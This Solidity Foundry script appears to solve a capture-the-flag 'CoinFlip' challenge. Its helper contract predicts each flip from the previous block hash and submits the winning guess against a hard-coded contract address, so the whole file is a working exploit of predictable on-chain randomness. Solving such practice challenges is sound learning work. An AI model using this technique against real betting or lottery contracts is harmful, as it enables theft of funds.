// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;
import {CoinFlip} from "../src/CoinFlip.sol";
import {Script } from "forge-std/Script.sol";
import "forge-std/console.sol";


contract Player {
    uint256 constant FACTOR = 57896044618658097711785492504343953926634992332820282019728792003956564819968;
    constructor(CoinFlip _coinflipInstance) {
        uint256 blockValue = uint256(blockhash(block.number - 1));
        uint256 coinFlip = blockValue / FACTOR;
        bool side = coinFlip == 1 ? true : false;

        _coinflipInstance.flip(side);
    }
}
contract CoinFlipSolution is Script{

    CoinFlip coinflipInstance = CoinFlip(0x6D83C80859E5D972a6Daa2eA6211e46667582822);
    
    function run() public payable {
        vm.startBroadcast();
        new Player(coinflipInstance);
        console.log("Consecutive Wins: ", coinflipInstance.consecutiveWins());
        vm.stopBroadcast();
    }
}